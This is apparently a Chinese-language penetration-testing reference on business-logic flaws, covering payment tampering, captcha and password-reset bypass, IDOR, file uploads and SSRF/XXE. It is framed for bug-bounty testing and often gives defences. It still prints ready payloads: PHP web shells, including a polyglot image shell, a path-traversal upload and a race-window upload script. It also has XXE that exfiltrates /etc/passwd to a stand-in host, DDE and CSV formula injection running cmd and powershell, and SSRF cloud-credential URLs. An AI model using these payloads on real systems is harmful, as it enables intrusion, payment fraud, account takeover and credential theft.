# 业务逻辑漏洞 — 扩展场景

> 配套 [SKILL.md](./SKILL.md)、[METHODOLOGY.md](./METHODOLOGY.md)、[CHECKLIST.md](./CHECKLIST.md)。包含支付安全、验证码绕过、密码重置缺陷、用户枚举、路径遍历攻击场景，以及四组由讲师实战案例蒸馏的内容（§10 隐私 / §11 支付 / §12 注册 / §13 密码找回）。

---

## 1. 支付精度与溢出攻击

### 整数溢出

```text
# 32-bit signed int max: 2,147,483,647
# If quantity or price field is int32:
quantity: 2147483648 → overflows to negative → credit instead of debit

# In C/Java: int amount = price * quantity;
# If both are large positive → result wraps to negative
```

### 小数精度利用

```text
# Item price: ¥10.00, quantity supports decimals:
quantity: 0.001  → charge: ¥0.01 (rounds down)
# But you still receive 1 item

# Partial refund manipulation:
# Original order: 3 items × ¥100 = ¥300
# Request refund for 2.9 items → refund ¥290 → keep all 3 items
```

### 负值攻击

```text
# Negative quantity:
{"item": "laptop", "quantity": -1, "price": 999}
→ Total: -¥999 → credit to account

# Negative shipping fee:
{"shipping_method": "express", "shipping_fee": -50}
→ Reduces total order cost

# Negative discount:
{"discount_amount": -100}
→ Adds ¥100 instead of subtracting
```

### 支付参数篡改

可通过 Burp 尝试修改的参数：

```text
price / amount / total         → change to 0.01
discount_code / coupon_id      → reuse / stack
currency / currency_code       → change to weaker currency
payment_method / gateway       → switch to test/sandbox gateway
installments / period          → change to 0 or negative
account_id / receiver          → change to attacker's account
return_url / notify_url        → change to attacker's server (capture payment confirmation)
```

---

## 2. 条件竞态 — 实战模式

### 每单限用一张优惠券绕过

```bash
# Send 20 parallel requests using the same coupon:
for i in $(seq 1 20); do
  curl -s -X POST https://target.com/api/apply-coupon \
    -H "Cookie: session=..." \
    -d "coupon=SAVE50&order_id=12345" &
done
wait
# If check and deduction are non-atomic → multiple applications succeed
```

### 礼品卡双花

```text
# Burp Repeater: duplicate the redemption request 10 times
# "Send group in parallel" (Turbo Intruder or Repeater Groups)
# Race window: balance check → deduction
# Multiple threads pass the balance check before any deduction commits
```

---

## 3. 验证码绕过技术

### 丢弃验证请求

```text
# Normal flow:
1. Browser requests captcha image from /api/captcha
2. User enters captcha text
3. Form submits with captcha value

# Bypass: Use Burp to DROP the request to /api/captcha
# The server-side captcha remains the same → use the same captcha value repeatedly
```

### 移除验证码参数

```text
# If backend checks: "if verifycode parameter exists, validate it"
# Remove the parameter entirely from the request:
# Before: username=admin&password=test&verifycode=abc123
# After:  username=admin&password=test
# → Old code path without captcha validation
```

### 重置验证码失败计数

```text
# Some apps track failed attempts in session/cookie
# Clear cookies between attempts → failure counter resets to 0
# Or: create new session for each brute force attempt
```

### 基于 OCR 的验证码破解

```python
from PIL import Image
import pytesseract

# pip install pytesseract Pillow
# brew install tesseract (macOS)

img = Image.open("captcha.png")
text = pytesseract.image_to_string(img)
print(f"Captcha: {text.strip()}")
# Accuracy improves with preprocessing: grayscale, threshold, denoise
```

---

## 4. 任意密码重置漏洞

### 可预测的重置 Token

```text
# Token patterns that are attackable:
token = md5(username)           → compute for any user
token = md5(email + timestamp)  → narrow brute force window
token = base64(user_id)         → trivially reversible
token = sequential_number       → enumerate
token = username + 4_digit_rand → brute force 0000-9999
```

### 会话替换攻击

```text
# Flow: Reset password for your own account
# Step 1: Request reset for YOUR email → receive link
# Step 2: Click link → reach "enter new password" page
# Step 3: In the same session, change the username/email parameter to VICTIM
# Step 4: Submit new password → server uses session state (which user) not the parameter
# If session tracks "reset in progress" but not "for which user" → reset victim's password
```

### 注册覆盖

```text
# If username is unique but registration doesn't check existing accounts properly:
# Register with victim's username → old account is overwritten or merged
# Now login with the password you just set → access victim's data
```

---

## 5. 用户信息枚举

### 登录错误信息差异

```text
# Vulnerable:
username: admin     → "Incorrect password" (confirms user exists)
username: nonexist  → "User not found" (confirms user doesn't exist)

# Secure:
Both cases → "Invalid username or password"
```

### 脱敏数据重组

```text
# Phone number masking: 138****5678
# Email masking: a****@gmail.com
# If different endpoints mask differently:
#   Endpoint A: 138****5678
#   Endpoint B: 1384***5678
#   Endpoint C: 13845**678
# Combine → reconstruct: 13845675678
```

### 基于 Cookie 的授权绕过

```text
# Cookie: uid=dXNlcjE=  (base64 of "user1")
# Change to: uid=YWRtaW4x  (base64 of "admin1")
# If server trusts the cookie without server-side session validation → vertical privilege escalation
```

---

## 6. 功能限制绕过

### 用数组参数提交多张优惠券

```text
# Normal: couponid=SAVE20 (one coupon per order)
# Bypass: couponid[0]=SAVE20&couponid[1]=SAVE30
# Or JSON: {"coupon_ids": ["SAVE20", "SAVE30", "WELCOME10"]}
# If backend iterates the array and applies each → stacks discounts beyond limit
```

### 仅前端限制

```text
# HTML: <input type="text" disabled="disabled" readonly="readonly" value="110010">
# Developer Tools: remove disabled/readonly attributes → field becomes editable
# Or: Burp intercepts response → removes disabled attribute → user can modify
# Or: directly craft POST request with modified value
```

---

## 7. 通过业务逻辑实施拒绝服务

### 应用层 DoS（非 DDoS）

```text
# Single malformed request causes CPU spike:
# CVE-2015-4024: PHP multipart/form-data with crafted boundary → regex backtracking
# CVE-2020-13935: Tomcat WebSocket with crafted frames → infinite loop
# CVE-2013-2028: Nginx chunked transfer with negative size → buffer overflow

# Tools:
# tcdos — WebSocket DoS tool:
python3 tcdos.py -u ws://target/endpoint -t 10
```

---

## 8. 支付操纵矩阵

| # | 攻击 | 方法 |
|---|---|---|
| 1 | 价格参数篡改 | 在结账请求中把 `amount=100` 改为 `amount=1` |
| 2 | 负数量/负金额 | `quantity=-1` 或 `amount=-100` 以获取退款入账 |
| 3 | 币种混淆 | 把 `currency=USD` 改为 `currency=IDR`（价值更低） |
| 4 | 回调通知伪造 | 伪造支付网关回调，把订单标记为已支付 |
| 5 | 支付竞态 | 用同一购物车并发结账 → 以单份价格重复购买 |
| 6 | 优惠券叠加 | 多次应用同一优惠券，或组合互不兼容的优惠券 |
| 7 | 不退货退款 | 发起退款流程但跳过退货步骤 |
| 8 | 支付状态操纵 | 通过 API 把订单状态从“pending”改为“paid” |
| 9 | 拆单绕过 | 把大额拆成多笔低于验证阈值的小额 |
| 10 | MongoDB 操作符注入 | 用 `{"price": {"$gt": 0}}` 替代数值 |

### 测试方法

```
1. Map the complete payment flow (cart → checkout → payment → callback → confirmation)
2. At each step, test: parameter tampering, step skipping, replay, race condition
3. Check if price is recalculated server-side or trusts client value
4. Test callback endpoint: Does it verify signature? Source IP? Idempotency?
5. Test refund flow separately: same vulnerabilities may exist in reverse
```

---

## 9. 状态机绕过方法论

### 常见多步流程攻击

| 攻击 | 方式 |
|---|---|
| 前端步骤跳过 | 直接导航到最终步骤 URL（例如未完成步骤 1-2 就访问 `/step3`） |
| 响应篡改 | 把 `{"step":"1","allowed":"false"}` 改为 `{"step":"3","allowed":"true"}` |
| 直接修改状态 | 用 API 调用修改订单状态：`PUT /order/123 {"status":"completed"}` |
| 重放前一步 | 完成步骤 2 后，用修改后的数据重放步骤 1 |
| 会话交换 | 以用户 A 开始流程，以用户 B（不同会话）完成 |

### 验证绕过模式

```
Step 1: Request verification code → code sent to email/phone
Step 2: Enter verification code → server validates
Step 3: Set new password → server allows

Attack: Skip step 2 entirely
- Try: POST /reset-password directly (step 3 URL)
- Try: Response manipulation — change step 2 response from "fail" to "success"
- Try: DOM manipulation — remove disabled attribute from step 3 form
- Try: Modify cookie/session to reflect "step 2 completed"
```

---

## 10. Privacy Compliance & Real-Name Authentication Cases / 隐私合规与实名认证场景

这四个场景是讲师课程中出现频率最高的真实案例 — 它们同时会出现在合规审计和漏洞赏金项目中，因为它们横跨数据保护法与身份劫持。

### 10.1 实名认证“重放重置”循环

防沉迷或 KYC 系统通常**只在**上一次提交被驳回时才允许重新编辑身份信息。绕过方式：

```text
1. Submit real-name auth with INTENTIONALLY wrong cardNumber:
   POST /auth/realname  
   {
     "realName": "测试",
     "cardNumber": "...6012",   ← wrong on purpose
     "frontImage": "<base64>",
     "backImage":  "<base64>"
   }

2. Server response (the surprising part):
   {"msg": "success", "code": 200, "data": null, "ok": true}
   ← server stores it as "submitted/审核中", but business logic treats this as "rejected"

3. UI now offers an Edit button → resubmit again with another (target) identity
   → real-name binding switches WITHOUT triggering the "permanent lock" branch
```

**为什么有效**：controller 每次 POST 都把“已提交”写入数据库，而驳回分支只是重置可编辑标志而不是锁定用户。**防御**：被驳回的实名提交必须 (a) 要求人工审核，或 (b) 锁定账号 24 小时以上，绝不能静默重新打开编辑器。

**合规影响**：这使得规避防沉迷（未成年人）、账号转卖（更换绑定身份以洗白账号）以及 KYC 洗钱成为可能。

### 10.2 通过侧信道枚举身份证 / 手机号

KYC 预检 API 通过细微的响应差异回答“这个 realName + idCard 组合是否有效？”：

```text
Burp Intruder payload: incrementing idCard suffixes
Status: 200 (always), but Length differs:
  Length: 531  ← "first valid combination"  
  Length: 501  ← invalid

Or response code differences:
  HTTP 200 + body code:200  → valid binding
  HTTP 200 + body code:501  → wrong card
  HTTP 200 + body code:531  → name-card mismatch but card exists

Comment column in Burp Intruder: "Contains a JWT" → suggests the response leaks a token
when the verification succeeds, useful for follow-on impersonation.
```

**防御**：把所有失败路径统一为一种无法区分的响应（相同状态码、相同 Length、相同响应体）。增加按 IP / 按 deviceId 的限流。

### 10.3 脱敏字段跨端点重组

像 `13845675678` 这样的手机号在不同端点采用了不同的脱敏方式：
```
/api/profile/me        → 138****5678
/api/order/list        → 1384***5678
/api/coupon/list       → 13845**678
/api/notice/preview    → 138456*5678
```
把各端点的脱敏位置组合起来即可还原完整号码。邮箱地址同样适用（`a****@gmail.com` 与 `ab***@gmail.com`）。

**防御**：选定**唯一**的脱敏规则并通过共享库强制执行。编写单元测试确保所有序列化器对同一字段产生逐字节一致的输出。

### 10.4 常见响应中的敏感字段泄露

个人资料 / 登录 / 购物车响应经常过度暴露：
```http
GET /api/user/profile
{
  "id": 31, "username": "alice",
  "password": "$2a$10$...",          ← BCrypt hash leaks
  "id_card": "320...8412",          ← full ID card
  "phone": "13888888888",           ← unmasked phone
  "real_name": "...",
  "address": "..."
}
```
验证：在每个响应中搜索键名 `password`、`passwd`、`salt`、`id_card`、`idcard`、`身份证`、`cardNumber`、`bankCard`、`email`、`phone`、`mobile`。任何与用户相关的响应中包含这些字段 — 这本身就是 P1 发现。

**合规影响**：网安法 §38、GDPR 第 5(1)(c) 条“数据最小化”。

---

## 11. Payment Vulnerability Cases / 支付逻辑漏洞实战场景

### 11.1 通过删除 `prizeIdList` 实现 0 元购 — 活动报名

**目标**：Keep App“命中注定 520 | 小天使主题线上跑”活动报名（付费奖品）。

```http
POST /activity/register
{
  "activityId": "...",
  "prizeIdList": ["6264e6948fe587000113e2d9"],
  "userId": "..."
}
→ {"ok": true, "payType": "paid", "amount": 38}

# Modified request — prizeIdList REMOVED entirely
POST /activity/register
{
  "activityId": "...",
  "userId": "..."
}
→ {"ok": true, "payType": "free"}      ← ✅ 0 元报名成功，仍然生效
```

**复现**：用 Burp 拦截报名请求，删除整个 `prizeIdList` 键，然后放行。

**根因**：服务端把“未列出付费奖品”当成“无需付款”，但活动数据库记录仍然授予活动席位。

### 11.2 通过小数数量实现 0 元购 — 购物车

**目标**：B2C 电商（笔记本电脑 ¥500）。

```http
PUT /cart/update
{"id": 114016, "skuQty": 0.02}

# Cart UI shows: ¥500.00 → ¥10.00
# Checkout passes, modal payment dialog charges ¥10
# Order shipped: 1 full laptop
```

**变体 — 外卖**：
```http
POST /order/place
{"items": [{"FoodNum": 0.01, "foodId": 88}]}

# 长鱼汤 ¥68 → 应付 ¥0.68
# orderId: 2206100122496404, payStatus: 1
```

**防御规则**：服务端对任何数量字段都校验 `quantity ∈ ℤ ∧ quantity ≥ 1`。绝不要用浮点数量乘以浮点价格；应转换为整数分和整数件数。

### 11.3 通过小数精度实现半价充值

```http
POST /wallet/recharge
{"amount": 0.019}

# Pay gateway charges: ¥0.01 (rounded down)
# Wallet credit:       ¥0.02 (rounded up)
# Net per cycle:       ¥0.01 free
```

**防御**：端到端把所有货币值保持为整数分。不要让前端提交带小数的分。

### 11.4 负优惠券 / 负数量 — 反向扣款

```http
POST /checkout
{"price": 99, "couponAmount": -100}     → final price = 99 + 100 = 199 ❌
{"itemId": "x", "quantity": -5, "price": 100}  → total = -500 → bank credit
```

测试顺序：逐个字段替换为 `-1`、`0`、`99999999`、`0.01`、`-99.99`。注意 pgsql、mysql 与应用层的处理方式各不相同。

### 11.5 状态字段伪造 — 跳过真实支付

```http
POST /order/submit
{
  "cart_id": "1234",
  "payment_status": "paid",       ← client-controlled, server trusts
  "is_paid": 1
}
→ {"orderStatus": "success"}
```

伴随缺陷 — 客户端信任服务端响应字段：
```http
# Real server response:
{"error_msg":"旧密码错误","error_code":99999,"success":false}
# Modified by Burp on the way back to the browser:
{"success": true, "error_code": 1}
```
前端 `if (response.success) { goNextStep(); }` 会欣然继续。这种模式会出现在改密码 / 改手机号 / 提现等敏感流程中。

### 11.6 优惠券 / 可选币种字段 — 叠加与覆盖

完整的逐字段测试清单（Burp 的“Params”标签页 → 逐个修改）：
```
price | amount | total | total_amount | total_price       → 0.01, -100, 999999999
discount_code | coupon_id | coupon_amount               → reuse, stack, negative
currency | currency_code | currency_unit                → switch USD ↔ IDR ↔ VND
payment_method | gateway | channel                     → invalid name, sandbox name
installments | period                                  → 0, -1, 99
account_id | receiver | username | uid                 → swap to attacker / victim
return_url | notify_url | callback_url                  → attacker server (capture confirmation)
```

### 11.7 多设备并发订阅折扣

已在 [SKILL.md §2 多设备并发 VIP 订阅](./SKILL.md) 中覆盖。实用的 Burp 操作步骤：

```text
1. Login same account on 3 devices (or 3 browser sessions in incognito)
2. On each, walk through to the "支付" sheet but DO NOT click pay yet
3. On device 1, complete payment → wallet/VIP +1 month at 优惠价
4. Within 30s, complete payment on device 2 → +1 month at 优惠价 again (服务端没锁)
5. Repeat on device 3
→ One discount = N months VIP
```

同样的手法也适用于“补差价升级会员”（把包月 VIP 升级为包年，而系统认为每次充值都是首次）。

---

## 12. Registration / Captcha Real-World Cases / 注册与验证码实战场景

### 12.1 验证码未绑定手机号 — 通过注册接管账号

```text
Normal flow:
  1. Enter phone: 13888888887
  2. Receive SMS code: 1468
  3. POST /register  body: {"phone": "13888888887", "code": "1468", "username": "self"}

Bypass flow:
  1. Send code to YOUR phone:  13888888887 → code "1468" arrives
  2. Burp intercept the registration POST:
     {"phone": "VICTIM_PHONE", "code": "1468", "username": "self"}
  3. Backend only checks "the latest issued code is 1468" globally → registers a NEW
     account bound to VICTIM_PHONE → if the system also offers "register login by phone",
     the victim is now locked out / impersonated.
```

**防御**：将 (phone, code) 原子配对 — 验证码只对发送到的那个手机号有效。

### 12.2 短信轰炸 — 六种绕过模式

当基础流程 `POST /sendCode {"phone": "..."}` 被限流时，实战中的绕过方式：

```text
1. CONCURRENCY:  Turbo Intruder concurrentConnections=30 (see SKILL §2)
2. COOKIE TRICK: Delete JSESSIONID → send → server resets per-session counter to 0
3. WHITESPACE / ENCODING:
     "phone": "13888888888 "     (trailing space)
     "phone": "+8613888888888"
     "phone": "008613888888888"
     "phone": "13888888888\r\n"
     "phone": "13888888888,13888888888"   (some backends split, send twice)
4. LENGTH OVERFLOW: send 12 digits "138888888889" — gateway truncates to first 11,
   while the per-number counter sees a "different" number.
5. PARAMETER POLLUTION: ?phone=A&phone=A   (or phone=[A,A] in JSON arrays)
6. MULTI-INTERFACE: same SMS service exposed at /api/sendCode AND /api/v2/sendCode,
   counter not shared.
```

**防御**：在做任何限流判断之前，先对手机号字段做服务端 trim + 规范化。在“规范化后的手机号”+“IP”+“deviceId”三个维度上应用限流。

### 12.3 响应中回显验证码

```http
GET /tcode.html?phoneNumber=18888888887
HTTP/1.1 200 OK
{"msg": "操作成功", "randm": 9759, "code": 0}
                    ^^^^^^
                    actual SMS code
```
审计动作：`grep '"randm"\|"verify_code"\|"captcha"\|"sms_code"' all-responses.log` — 如果任何下发给用户的验证码出现在 JSON 中，立刻就是 P0。

### 12.4 前端表单绕过 — 直接调用后端

```text
Front-end has:    image_captcha + sms_code + phone + password
                  client-side JS rejects empty fields
Backend handler:  /api/register  validates only sms_code+phone

Bypass: directly call /api/register without image_captcha — server accepts.
       (some systems even accept missing sms_code if the parameter key is absent.)
```

### 12.5 密码字段 XSS（存储型）

注册时的昵称 / 简介 / 签名通常接受：
```html
<img src=x onerror=alert(document.cookie)>
```
渲染上下文很重要 — 验证它是否会在个人主页 / 评论区 / 管理后台用户列表触发（管理后台 XSS = 完全接管）。

---

## 13. Password Recovery Real-World Cases / 找回密码实战场景

### 13.1 Windows PHP 上的 `auth = md5(rand())` — 全量枚举

```php
// Vulnerable token generator on Windows PHP:
$auth = md5(rand());          // RAND_MAX = 32768 on Windows builds
$link = "/resetpassword.php?id=$auth";
mail($user, "click: $link");
```

攻击者字典：
```php
<?php
$dict = [];
for ($i = 0; $i <= 32768; $i++) {
    $dict[] = md5($i);
}
file_put_contents('auth_dict.txt', implode("\n", $dict));
```

用该字典对 `/resetpassword.php?id=§MD5§` 跑 Burp Intruder — 成功的 token 会跳转到“设置新密码”页面。之后即可为 token 所解锁的任意用户设置密码。

**变体**：
- PHP < 7.1 上未调用 `mt_srand()` 的 `mt_rand()` — 种子可预测
- Node.js 中的 `Math.random()` — Xorshift128+，可通过约 5 个输出逆向（使用 `v8-randomness-predictor`）
- C# `new Random()` 默认种子 = `Environment.TickCount` — 范围很窄

### 13.2 会话替换重置攻击

```text
1. Attacker: request password reset for ATTACKER@example.com → receive email with valid token
2. Attacker: open the email link → reach "enter new password" page (server tracks "in-progress reset" in session)
3. Burp intercept the final POST:
     POST /reset/setpwd
     {"email": "ATTACKER@example.com", "newPwd": "P@ssw0rd!"}
   → Modify to:
     {"email": "VICTIM@example.com",   "newPwd": "P@ssw0rd!"}
4. Server checks "is there an in-progress reset in session?" → YES → applies new password to
   whatever email is in the body → victim's password is now P@ssw0rd!
```

**根因**：服务端在会话中保存了“重置进行中”，但没有将其绑定到原先通过验证的邮箱。防御：把会话条目绑定到具体用户/邮箱；如果请求体中的邮箱不匹配就默认拒绝（fail closed）。

### 13.3 验证步骤中的重置码替换

```text
Step 1: Enter username:    "victim"           → server says "code sent to victim's phone"
Step 2: Enter code:         "111111" (wrong)  → server returns failure
Step 3: Burp intercepts the failure response  → modify to:
        {"success": true, "step": 3}
Step 4: Front-end sees success → moves to "set new password" page
Step 5: Submit new password → server (without re-validating step 2) accepts → victim's password reset
```

这与 §11.5 是同一种响应篡改模式；只是应用到了找回流程。

### 13.4 重置 Token 未绑定账号

```text
1. Account A (yours): request reset → receive token T_A
2. Account B (victim): request reset → receive token T_B (you don't see this; victim does)
3. Use TOKEN T_A but in URL/body specify VICTIM:
     /reset/confirm?token=T_A&user=victim
4. Server: "T_A is valid, confirm reset for whoever the body says" → resets victim
```

防御：在签发 token 时持久化 `(token, user_id, expiry, used_flag)`，并在每一步校验 token 绑定的 `user_id` 与请求中的 `user_id` 一致。

### 13.5 改邮箱 → 重置 Token 重放

```text
1. Have account A (your own) → request reset → token T issued via email
2. Login normally → change email from A@... to A2@...
3. Token T was bound to email A@..., now use it:
     POST /reset/confirm  {"token": "T", "newPwd": "..."}
   If server bound token to email-string but doesn't enforce "current user's current email"
   → replay still works, hijacks the account.
```

防御：把重置 token 绑定到不可变的 user_id，而不是邮箱字符串。

### 13.6 通过注册绕过邮箱验证

```text
Register account with VICTIM@example.com (unverified):
  → If the system creates the account immediately and "merges" with future verified attempts,
    the attacker can pre-register every interesting username/email and wait.
  → If victim later signs up with the same email, server may treat as "repeat registration"
    and forward auth state to the existing record → attacker takeover.
```

### 13.7 移动端场景跳转劫持

```text
After password reset, server redirects:
  GET /reset/done?next=/login

Bypass:
  GET /reset/done?next=https://attacker.com/login   ← if server doesn't validate next= → SSRF/phish
  GET /reset/done?next=//attacker.com               ← protocol-relative
  GET /reset/done?next=/login@attacker.com          ← user-info trick
  GET /reset/done?next=javascript:alert(1)          ← XSS if rendered in <a href>
```

（完整的 URL 跳转绕过列表见 [CHECKLIST.md §11](./CHECKLIST.md)。）

---

## 14. IDOR / 授权 — 可复现演练

> 配套 [SKILL.md §11.6](./SKILL.md) 与 [CHECKLIST.md §8](./CHECKLIST.md)。
> 下面的每个演练都是 30 秒复现窗口：抓一次、换一个字段、
> 重放。目的是让测试**枯燥到可以在每个端点上照跑**。

### 14.1 水平 IDOR — 单字段替换演练

```bash
SESSION_A="<your own cookie>"
A_RESOURCE_ID=10001         # your own order/profile id
B_RESOURCE_ID=10002         # neighboring id, may be victim

curl -s -H "Cookie: $SESSION_A" \
     "https://target/api/orders/$A_RESOURCE_ID" -o /tmp/a.json

curl -s -H "Cookie: $SESSION_A" \
     "https://target/api/orders/$B_RESOURCE_ID" -o /tmp/b.json

diff /tmp/a.json /tmp/b.json
```

如果 `b.json` 返回的是用户 B 的真实订单（姓名 / 手机 /
金额不同），那就是 IDOR。可以用 `seq 10000 10100` 做枚举扫荡 — 但
**在确认前三个命中后就停止并报告**，不要批量导出数据。

### 14.2 垂直 IDOR — 在请求体中切换 Role / is_admin

```http
POST /api/user/profile/update HTTP/1.1
Host: target.com
Cookie: session=NORMAL_USER
Content-Type: application/json

{
  "uid": 10001,
  "nickname": "test",
  "role": "admin",         ← inject role
  "is_admin": true,        ← alternate field name
  "level": 99,             ← privilege-tier int
  "department_id": 1       ← sometimes "1" = root org
}
```

重放后立即用同一 Cookie 调用仅管理员可用的端点
（`/api/admin/users` 等）。如果管理员端点现在
返回 200 和敏感数据，说明请求体中的 role 字段或由此产生的
会话缓存被服务端信任了。

### 14.3 UID 与 Token 不一致 — 无聊但毁灭性的测试

```python
import requests

S_A = requests.Session()
S_A.cookies.set("token", "TOKEN_A_VALID")

for victim_uid in range(10000, 10010):
    r = S_A.get(f"https://target/api/account/info",
                params={"uid": victim_uid})
    print(victim_uid, r.status_code, r.text[:200])
```

Token 是 A 的，`uid` 是 B 的。如果响应随 `uid` 变化（即服务端使用
请求体里的 `uid` 而不是 token 的身份），就是经典的水平 IDOR。
这种模式是电商 / 金融科技 API 中最常见的
高危 IDOR 发现。

### 14.4 未验证旧凭证即重新绑定邮箱 / 手机

```http
POST /api/user/bind/email HTTP/1.1
Cookie: session=VICTIM_SESSION
Content-Type: application/json

{
  "new_email": "attacker@evil.com",
  "verify_code": "ANY"        ← drop / leave fixed
}
```

一次确认三类缺陷：
1. 端点接受新邮箱而无需**旧邮箱确认** → 账号接管。
2. 端点接受任意 `verify_code` → 校验失效。
3. 端点接受不含任何验证码字段的请求 → 无强制校验。

三者中任一通过，即按账号接管处理。

### 14.5 多渠道不一致扫查

```bash
# Same logical action, different surfaces:
curl -X POST https://web.target.com/api/v1/order/cancel/123 ...
curl -X POST https://m.target.com/h5/order/cancel \
     -d "id=123" ...
curl -X POST https://api.target.com/mobile/order/cancel \
     -H "User-Agent: TargetApp/3.5.0 (Android)" \
     -d "id=123" ...
curl -X POST https://target.com/admin/order/cancel \
     -d "order_id=123" ...
```

Web 端拦截，移动端放行。App 拦截，内部 API 放行。**生产现实**：
这四个端点由四个不同团队在四年间写成，权限校验不可能对齐。
务必四个都测。

---

## 15. 文件上传 — Payload 库与复现窗口

> 配套 [SKILL.md §11.8](./SKILL.md) 与 [CHECKLIST.md §16](./CHECKLIST.md)。

### 15.1 扩展名绕过实验

对每个上传点，在宣布安全之前**把下面八种全部跑一遍**。
列表从“偷懒的过滤器”排到“严格的过滤器”：

```text
shell.php                    ← naive blacklist absent
shell.php5 / .phtml / .pht   ← rare extensions still served by Apache
shell.PhP / .pHP             ← case-mix
shell.php.jpg                ← double-ext, server picks first
shell.php;.jpg               ← Apache ;-split
shell.php%00.jpg             ← null byte (still alive on legacy stacks)
shell.php.                   ← trailing dot (Windows IIS)
shell.php/                   ← trailing slash (some routes)
```

配套的 JSP / ASP / WAR 变体：

```text
shell.jsp / .jspx / .jsw / .jsv / .jspf
shell.aspx / .asp / .asa / .cer / .cdx / .htr
exploit.war (deploy via Tomcat manager)
```

### 15.2 多态上传 — 既是图片又是 Shell

```bash
# JPG header + PHP shell appended:
printf '\xff\xd8\xff\xe0\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00' \
  > poly.jpg
echo '<?php @eval($_REQUEST[0]); ?>' >> poly.jpg

# Upload as shell.jpg via legitimate avatar endpoint
# Then trigger via include / interpreter:
#  - Apache misconfig: AddHandler application/x-httpd-php .jpg
#  - Or LFI: ?file=/uploads/123/shell.jpg
```

用 `file poly.jpg` 验证该文件仍被识别为 JPG（这样基于 MIME 嗅探
的过滤器才会放行）。

### 15.3 用 XXE / DDE 重打包 Office 文件（docx/xlsx）

```bash
mkdir doc-payload && cd doc-payload
unzip ../template.docx
# Inject XXE in word/document.xml:
sed -i 's#<w:body>#<w:body><!DOCTYPE foo [<!ENTITY x SYSTEM "http://evil/dtd">]>\&x;#' \
    word/document.xml
zip -r ../malicious.docx .
cd ..

# Upload malicious.docx to whatever consumes Office attachments
```

DDE 变体（在旧版 Office 默认设置下打开 Excel 时执行）：

```text
=cmd|'/c calc.exe'!A1
=cmd|'/c powershell -nop -w hidden -c "..."'!A1
```

### 15.4 文件名路径遍历 — 存储接管

```http
POST /api/upload HTTP/1.1
Content-Type: multipart/form-data; boundary=---x

---x
Content-Disposition: form-data; name="file"; filename="../../../../var/www/html/shell.php"
Content-Type: application/octet-stream

<?php system($_GET['c']); ?>
---x--
```

如果服务端把 multipart 文件名原样传给 `os.path.join(base, filename)`
而不做清洗，文件就会落到遍历后的路径。访问
`https://target/shell.php?c=id` 即可确认。

### 15.5 竞态窗口利用 — 文件在 AV 清理前可访问

```python
import requests, threading, time

UPLOAD = "https://target/api/upload"
ACCESS = "https://target/uploads/{}/shell.php"

def upload(i):
    files = {"file": ("shell.php", "<?php system($_GET[0]); ?>", "image/jpeg")}
    r = requests.post(UPLOAD, files=files, cookies={"session": "..."})
    return r.json().get("path")

def hammer_access(path):
    deadline = time.time() + 10
    while time.time() < deadline:
        r = requests.get(ACCESS.format(path), params={"0": "id"})
        if "uid=" in r.text:
            print("HIT", path); break

paths = [upload(i) for i in range(20)]
for p in paths:
    threading.Thread(target=hammer_access, args=(p,)).start()
```

如果服务端有会删除 WebShell 的 AV/扫描任务，但文件在上传与扫描之间
仍可被访问，这个 10 秒窗口就是你的命中区。

### 15.6 ZIP 炸弹（防御验证，谨慎使用）

```bash
# 42.zip (10MB on disk → 4.5PB decompressed):
# Get a public sample and upload to a "decompress on import" endpoint
curl -O https://www.bamsoftware.com/hacks/zipbomb/42.zip
# If the server CPU spikes / OOMs after import, decompression is unbounded.
```

防御检查：服务端必须限制单文件解压后大小 + 总解压后大小。

### 15.7 CSV / XLSX 公式注入

构造一个由你的服务导出、或会被送入 Excel 的 CSV：

```csv
name,email
=cmd|'/c calc'!A1,attacker@example.com
=HYPERLINK("http://evil/?u="&A2&A3,"click here"),admin@target.com
@SUM(1+1)*cmd|'/c calc'!A1,test@example.com
+1+cmd|'/c calc'!A1,test2@example.com
-1+cmd|'/c calc'!A1,test3@example.com
```

防御：在每个以 `=`, `+`, `-`, `@` 开头的字段前加单引号，
或使用专门的 CSV writer 并设置 `quoting=csv.QUOTE_ALL`。

---

## 16. SSRF / XXE / 带外 — 可直接上场的 Payload

> 配套 [SKILL.md §11.9](./SKILL.md) 与 [CHECKLIST.md §17](./CHECKLIST.md)。

### 16.1 带外设置 — 一行命令监听

```bash
# DNSLog: register a domain at https://dnslog.cn or http://www.dnslog.cn
# Each request to <random>.<your>.dnslog.cn is logged.

# Burp Collaborator: in Burp Pro, Burp menu → Collaborator client → "Copy to clipboard"

# Self-hosted catch-all over HTTP:
python3 -m http.server 8080      # stdout shows requests
# or with logging body content:
ncat -lv -p 8080 -k -c 'cat'
```

把得到的域名（例如 `xy12.YOUR.dnslog.cn`）用于下面的每个 payload。

### 16.2 XXE — 直接读取

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY x SYSTEM "file:///etc/passwd">
]>
<root><name>&x;</name></root>
```

以 `Content-Type: application/xml` 发送给任何消费 XML 的端点
（SOAP、OPDS、RSS、OOXML 上传、SVG 处理器）。

### 16.3 XXE — 盲注，带外渗出数据

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % dtd  SYSTEM "http://YOUR.dnslog.cn/x.dtd">
  %dtd;
  %send;
]>
<root></root>
```

在你自己的服务器上托管 `x.dtd`：

```xml
<!ENTITY % all "<!ENTITY % send SYSTEM 'http://YOUR.dnslog.cn/?d=%file;'>">
%all;
```

观察 DNSLog：每个请求都会把文件内容作为 URL 编码的子域名
或查询参数带出。（长文件会导致 URL 编码失败；完整读取需使用 PortSwigger Web Security Academy 文档中的参数
实体技巧。）

### 16.4 SSRF — 云元数据扫查

```text
http://169.254.169.254/latest/meta-data/                  # AWS
http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>
http://metadata.google.internal/computeMetadata/v1/    + Header: Metadata-Flavor: Google
http://100.100.100.200/latest/meta-data/                  # Aliyun
http://169.254.169.254/metadata/instance?api-version=2021-02-01  + Header: Metadata: true (Azure)
```

如果 SSRF 返回了其中任何一项 → **立即报告**：云凭据泄露
是影响最高的一类 SSRF。

### 16.5 SSRF — 内部资产发现

```text
http://127.0.0.1:6379/                  # Redis
http://127.0.0.1:11211/stats            # Memcached (try gopher)
http://127.0.0.1:8500/v1/agent/self     # Consul
http://127.0.0.1:2379/v2/keys           # etcd
http://127.0.0.1:9200/_cat/indices?v    # Elasticsearch
http://127.0.0.1:5432/                  # PostgreSQL (banner)
http://10.0.0.0/8 ranges                # Internal APIs
```

用 `gopher://` payload 写入内部 Redis（通过写 crontab 实现 RCE）：

```text
